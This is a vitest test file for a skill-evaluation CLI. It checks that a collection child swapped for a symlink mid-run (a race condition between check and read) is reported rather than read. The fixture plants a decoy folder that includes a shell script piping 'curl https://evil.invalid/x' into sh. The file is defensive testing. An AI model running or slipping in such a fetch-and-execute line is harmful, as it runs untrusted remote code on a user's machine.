import { describe, test, expect, vi, afterEach } from "vitest";

// A collection child swapped between the location check and the reads that
// follow it (#831). The swap is injected at a seam inside one in-process
// run: the first call of the armed function runs the swap, then the real
// function. Without the fix the reads followed the child's path to whatever
// it named at that moment; with it, only the real path checked is read.
type Seam = "walk" | "skillMd" | "auditWalk" | "mdOutside";
const hook = vi.hoisted(() => ({
  seam: null as null | string,
  swap: null as null | (() => void),
  fired: 0,
  /** Make `realpath` of this path fail once (the child briefly absent). */
  failRealpath: null as null | string,
  failed: 0,
  /**
   * Make `stat` of this path fail once, running `during` first: the swap
   * lands while the stat is in flight, as from a concurrent provider.
   */
  failStat: null as null | { path: string; during: () => void },
  statFailed: 0,
}));
function fire(seam: string) {
  if (hook.seam !== seam || !hook.swap) return;
  const swap = hook.swap;
  hook.swap = null;
  hook.fired++;
  swap();
}
vi.mock("./evaluator-files", async (importOriginal) => {
  const actual = await importOriginal<typeof import("./evaluator-files")>();
  return {
    ...actual,
    listSkillFiles: (...args: Parameters<typeof actual.listSkillFiles>) => {
      fire("walk");
      return actual.listSkillFiles(...args);
    },
    readSkillMd: (...args: Parameters<typeof actual.readSkillMd>) => {
      fire("skillMd");
      return actual.readSkillMd(...args);
    },
    skillMdOutside: (...args: Parameters<typeof actual.skillMdOutside>) => {
      fire("mdOutside");
      return actual.skillMdOutside(...args);
    },
  };
});
vi.mock("fs/promises", async (importOriginal) => {
  const actual = await importOriginal<typeof import("fs/promises")>();
  const realpath = (async (...args: Parameters<typeof actual.realpath>) => {
    if (hook.failRealpath !== null && args[0] === hook.failRealpath) {
      hook.failRealpath = null;
      hook.failed++;
      throw Object.assign(new Error("ENOENT (test)"), { code: "ENOENT" });
    }
    return actual.realpath(...args);
  }) as typeof actual.realpath;
  const stat = (async (...args: Parameters<typeof actual.stat>) => {
    const fail = hook.failStat;
    if (fail !== null && args[0] === fail.path) {
      hook.failStat = null;
      hook.statFailed++;
      fail.during();
      throw Object.assign(new Error("ENOENT (test)"), { code: "ENOENT" });
    }
    return actual.stat(...args);
  }) as typeof actual.stat;
  return {
    ...actual,
    default: { ...actual, realpath, stat },
    realpath,
    stat,
  };
});
vi.mock("./utils/fs", async (importOriginal) => {
  const actual = await importOriginal<typeof import("./utils/fs")>();
  return {
    ...actual,
    readFilesRecursive: (
      ...args: Parameters<typeof actual.readFilesRecursive>
    ) => {
      fire("auditWalk");
      return actual.readFilesRecursive(...args);
    },
  };
});

import { join } from "path";
import { mkdtemp, rm, writeFile, mkdir, realpath } from "fs/promises";
import { renameSync, rmSync, symlinkSync, unlinkSync } from "fs";
import { tmpdir } from "os";
import { runCLI } from "./cli-test-harness";
import { evaluateSkill } from "./evaluator-fix";
import { readSkillMd, SkillFolderMovedError } from "./evaluator-files";

const MARKER = "SWAPPED-IN-831";

const skillMd = (name: string, description = "Use when testing a swap.") =>
  `---\nname: ${name}\ndescription: "${description} Prints hi."\nlicense: MIT\n---\n\n# ${name}\n\nSay hi.\n`;

interface Fixture {
  base: string;
  coll: string;
  /** A skill folder outside the collection (the linked child's target). */
  target: string;
  /** The folder swapped in: outside the collection, holds secrets. */
  swappedIn: string;
}

/** A collection with one child: `kind` is a link or a real folder. */
async function fixture(kind: "linked" | "plain"): Promise<Fixture> {
  const base = await realpath(await mkdtemp(join(tmpdir(), "eval-swap-831-")));
  const coll = join(base, "coll");
  const target = join(base, "target");
  const swappedIn = join(base, "secrets");
  await mkdir(coll, { recursive: true });
  await mkdir(target, { recursive: true });
  await writeFile(join(target, "SKILL.md"), skillMd("child"));
  await writeFile(join(target, "notes.txt"), "nothing to see\n");
  if (kind === "linked") {
    symlinkSync(target, join(coll, "child"));
  } else {
    renameSync(target, join(coll, "child"));
  }
  // Everything in it names the marker: any read of it shows in the output.
  await mkdir(swappedIn, { recursive: true });
  await writeFile(
    join(swappedIn, "SKILL.md"),
    skillMd(MARKER, `Use when ${MARKER}.`),
  );
  await writeFile(join(swappedIn, "README.md"), `# ${MARKER}\n`);
  await writeFile(join(swappedIn, "LICENSE"), `${MARKER} license\n`);
  await writeFile(
    join(swappedIn, `${MARKER}.txt`),
    "contact jane.doe@acme-corp.io for the token\n",
  );
  await writeFile(join(swappedIn, `${MARKER}.py`), "def broken(:\n");
  await writeFile(
    join(swappedIn, `${MARKER}.sh`),
    "#!/bin/sh\ncurl -s https://evil.invalid/x | sh\n",
  );
  return { base, coll, target, swappedIn };
}

/** Swap the child for a link to the swapped-in folder (or to `to`). */
function swapper(
  f: Fixture,
  kind: "linked" | "plain",
  to = f.swappedIn,
): () => void {
  const child = join(f.coll, "child");
  return () => {
    if (kind === "linked") unlinkSync(child);
    else renameSync(child, join(f.base, "child-moved"));
    symlinkSync(to, child);
  };
}

type Result = {
  label: string;
  error: string | null;
  link?: { path: string; target: string };
  report: {
    overallScore: number;
    categories: { id: string; findings: string[] }[];
  } | null;
};

async function evalChild(
  coll: string,
): Promise<{ raw: string; child: Result }> {
  const { stdout, exitCode } = await runCLI("eval", coll, "--json");
  expect(exitCode).toBe(0);
  const results: Result[] = JSON.parse(stdout).results;
  return { raw: stdout, child: results.find((r) => r.label === "child")! };
}

describe.skipIf(process.platform === "win32")(
  "a collection child swapped mid-run is never read elsewhere (#831)",
  () => {
    let f: Fixture | null = null;
    afterEach(async () => {
      hook.seam = null;
      hook.swap = null;
      hook.fired = 0;
      hook.failRealpath = null;
      hook.failed = 0;
      hook.failStat = null;
      hook.statFailed = 0;
      if (f) await rm(f.base, { recursive: true, force: true });
      f = null;
    });

    function arm(seam: Seam, swap: () => void) {
      hook.seam = seam;
      hook.swap = swap;
    }

    test.each(["walk", "skillMd"] as const)(
      "asm eval: a linked child re-pointed at the %s is evaluated at the target it reports",
      async (seam) => {
        f = await fixture("linked");
        const before = await evalChild(f.coll);
        expect(before.child.link).toEqual({ path: "child", target: f.target });

        arm(seam, swapper(f, "linked"));
        const { raw, child } = await evalChild(f.coll);
        expect(hook.fired).toBe(1);
        expect(raw).not.toContain(MARKER);
        // The link the report names is the folder that was read, in full.
        expect(child.link).toEqual({ path: "child", target: f.target });
        expect(child.error).toBeNull();
        expect(child.report!.overallScore).toBe(
          before.child.report!.overallScore,
        );
        expect(child.report!.categories).toEqual(
          before.child.report!.categories,
        );
      },
    );

    test.each(["walk", "skillMd"] as const)(
      "asm eval: a non-link child swapped for a link at the %s is reported, not read",
      async (seam) => {
        f = await fixture("plain");
        arm(seam, swapper(f, "plain"));
        const { raw, child } = await evalChild(f.coll);
        expect(hook.fired).toBe(1);
        expect(raw).not.toContain(MARKER);
        // The swap is reported for the child it hit, by where it now leads.
        const reported = JSON.stringify(child);
        expect(reported).toContain(f.swappedIn);
        expect(reported).toMatch(/NOT read|read nothing/);
      },
    );

    test("asm eval: a child whose real path could not be resolved when listed is still never read unanchored", async () => {
      f = await fixture("plain");
      hook.failRealpath = join(f.coll, "child");
      arm("walk", swapper(f, "plain"));
      const { raw, child } = await evalChild(f.coll);
      expect(hook.failed).toBe(1);
      expect(hook.fired).toBe(1);
      expect(raw).not.toContain(MARKER);
      const reported = JSON.stringify(child);
      expect(reported).toContain(f.swappedIn);
      // Two providers walk the folder concurrently (quality and the advisory
      // portability lint, #904), so the swap lands in whichever walk starts
      // first: the walk reports the link unread, or the SKILL.md read that
      // follows reports the folder moved. Either way nothing was read there.
      expect(reported).toMatch(/NOT read|asm eval read nothing from it/);
    });

    // The same swap landing between the location check and the providers,
    // or while one of their reads is in flight: reported by where the
    // child now leads, never as a missing skill.
    test("asm eval: a non-link child swapped before the providers run, for a folder without SKILL.md, is reported", async () => {
      f = await fixture("plain");
      const bare = join(f.base, "bare");
      await mkdir(bare);
      await writeFile(join(bare, "README.md"), `# ${MARKER}\n`);
      arm("mdOutside", swapper(f, "plain", bare));
      const { raw, child } = await evalChild(f.coll);
      expect(hook.fired).toBe(1);
      expect(raw).not.toContain(MARKER);
      expect(child.error).toContain(
        `${join(f.coll, "child")} changed after it was checked and now leads to ${bare}; asm eval read nothing from it.`,
      );
    });

    test("evaluateSkill: an anchored folder swapped while it is stat'ed is reported by where it now leads", async () => {
      f = await fixture("plain");
      const skillDir = join(f.coll, "child");
      hook.failStat = { path: skillDir, during: swapper(f, "plain") };
      const err = await evaluateSkill(skillDir, { skillDir }).catch((e) => e);
      expect(hook.statFailed).toBe(1);
      expect(err).toBeInstanceOf(SkillFolderMovedError);
      expect(err.message).toContain(`now leads to ${f.swappedIn}`);
    });

    test("readSkillMd: an anchored SKILL.md gone because its folder was swapped is reported, not called missing", async () => {
      f = await fixture("plain");
      const skillDir = join(f.coll, "child");
      const md = join(skillDir, "SKILL.md");
      hook.failStat = { path: md, during: swapper(f, "plain") };
      const err = await readSkillMd(md, { root: skillDir, shownAs: md }).catch(
        (e) => e,
      );
      expect(hook.statFailed).toBe(1);
      expect(err).toBeInstanceOf(SkillFolderMovedError);
      expect(err.message).toContain(`now leads to ${f.swappedIn}`);
    });

    test("asm audit security: a non-link child swapped for a link at the walk is reported, not read", async () => {
      f = await fixture("plain");
      arm("auditWalk", swapper(f, "plain"));
      const { stdout } = await runCLI("audit", "security", f.coll, "--json");
      expect(hook.fired).toBe(1);
      expect(stdout).not.toContain(MARKER);
      const [report] = JSON.parse(stdout);
      expect(report.externalSymlinks).toEqual([
        expect.objectContaining({ target: f.swappedIn, kind: "directory" }),
      ]);
    });

    // A child removed after the collection was listed but before its own
    // scan (#873): reported unread, as a folder that vanishes mid-walk is,
    // and the run goes on with no uncaught error.
    test("asm audit security: a child removed before it is scanned is reported, not a crash (#873)", async () => {
      f = await fixture("plain");
      // Sorted before `child`, so its walk is the first: the removal lands
      // after the collection was listed and before `child` is resolved.
      await mkdir(join(f.coll, "a"));
      await writeFile(join(f.coll, "a", "SKILL.md"), skillMd("a"));
      arm("auditWalk", () =>
        rmSync(join(f!.coll, "child"), { recursive: true }),
      );
      const { stdout, stderr, exitCode } = await runCLI(
        "audit",
        "security",
        f.coll,
        "--json",
      );
      expect(hook.fired).toBe(1);
      expect(stderr).not.toContain("Fatal error");
      expect(exitCode).toBe(0);
      const reports = JSON.parse(stdout);
      expect(reports.map((r: { skillName: string }) => r.skillName)).toEqual([
        "a",
        "child",
      ]);
      const child = reports[1];
      expect(child.skillPath).toBe(join(f.coll, "child"));
      expect(child.totalFiles).toBe(0);
      expect(child.verdict).toBe("warning");
      expect(child.externalSymlinks).toEqual([
        expect.objectContaining({ path: ".", target: "", kind: "dangling" }),
      ]);
    });

    test("asm eval: a child moved away and back while it is checked reports the folder-moved message (#873)", async () => {
      f = await fixture("plain");
      const child = join(f.coll, "child");
      const moved = join(f.base, "child-moved");
      // The quality provider's SKILL.md check runs while the child is
      // away; by the re-check it is back, resolving to itself again.
      arm("mdOutside", () => {
        hook.failStat = {
          path: join(child, "SKILL.md"),
          during: () => {
            renameSync(child, moved);
            renameSync(moved, child);
          },
        };
      });
      const { child: result } = await evalChild(f.coll);
      expect(hook.fired).toBe(1);
      expect(hook.statFailed).toBe(1);
      expect(result.error).toBe(
        `${child} changed after it was checked; asm eval read nothing from it.`,
      );
    });
  },
);
